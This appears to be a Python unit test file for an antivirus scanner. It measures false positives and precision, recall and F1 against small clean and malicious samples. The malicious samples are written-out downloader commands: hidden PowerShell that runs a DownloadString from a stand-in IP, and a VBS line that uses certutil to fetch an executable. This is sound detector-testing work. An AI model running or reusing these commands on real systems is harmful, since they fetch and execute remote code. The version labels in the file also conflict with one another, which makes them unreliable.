"""
BI Antivirus v2.7.0 — Windows Scanner Precision, Recall, F1 & False-Positive Regression Tests.
"""

import shutil
import tempfile
import time
import tracemalloc
import unittest
from pathlib import Path
from unittest.mock import patch

from bi_antivirus.config import APP_VERSION
from bi_antivirus.core.detector import ThreatDetector


class TestV270ScannerOverhaul(unittest.TestCase):
    def setUp(self):
        self.tmp_dir = Path(tempfile.mkdtemp(prefix="bi_v270_win_"))
        self.detector = ThreatDetector(enable_heuristics=True)

    def tearDown(self):
        shutil.rmtree(self.tmp_dir, ignore_errors=True)

    def test_version_is_2_7_2(self):
        self.assertEqual(APP_VERSION, "2.7.3")

    def test_authenticode_trusted_binary_suppresses_false_positive(self):
        dummy_exe = self.tmp_dir / "legit_signed_app.exe"
        dummy_exe.write_bytes(b"MZ" + b"\x00" * 512)
        with patch(
            "bi_antivirus.core.detector.AuthenticodeVerifier.verify_file_signature",
            return_value={"is_signed": True, "is_trusted": True, "status": "TRUSTED"},
        ):
            res = self.detector.analyze_file(dummy_exe)
            self.assertFalse(res["is_threat"])

    def test_precision_recall_f1_dataset_benchmark(self):
        clean_samples = []
        for i in range(5):
            p = self.tmp_dir / f"clean_{i}.txt"
            p.write_text(f"Legitimate application documentation #{i}\nAll rights reserved.", encoding="utf-8")
            clean_samples.append(p)

        mal_samples = []
        ps_obf = self.tmp_dir / "dropper.ps1"
        ps_obf.write_text(
            "powershell -WindowStyle Hidden -EncodedCommand SQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuAA== "
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://192.0.2.1/payload.ps1')",
            encoding="utf-8",
        )
        mal_samples.append(ps_obf)

        vbs_dropper = self.tmp_dir / "stage.vbs"
        vbs_dropper.write_text(
            "CreateObject(\"WScript.Shell\").Run \"cmd /c certutil -urlcache -split -f http://192.0.2.1/a.exe\", 0",
            encoding="utf-8",
        )
        mal_samples.append(vbs_dropper)

        tracemalloc.start()
        t0 = time.perf_counter()

        fp = 0
        for c in clean_samples:
            if self.detector.analyze_file(c)["is_threat"]:
                fp += 1

        tp = 0
        fn = 0
        for m in mal_samples:
            if self.detector.analyze_file(m)["is_threat"]:
                tp += 1
            else:
                fn += 1

        elapsed = max(0.001, time.perf_counter() - t0)
        _, peak_bytes = tracemalloc.get_traced_memory()
        tracemalloc.stop()

        precision = tp / (tp + fp) if (tp + fp) else 0.0
        recall = tp / (tp + fn) if (tp + fn) else 0.0
        f1 = (2 * precision * recall / (precision + recall)) if (precision + recall) else 0.0

        self.assertEqual(fp, 0)
        self.assertEqual(fn, 0)
        self.assertGreaterEqual(precision, 0.99)
        self.assertGreaterEqual(recall, 0.99)
        self.assertGreaterEqual(f1, 0.99)
        self.assertGreater(len(clean_samples) + len(mal_samples), 0)
        self.assertLess(peak_bytes / (1024 * 1024), 50.0)


if __name__ == "__main__":
    unittest.main()
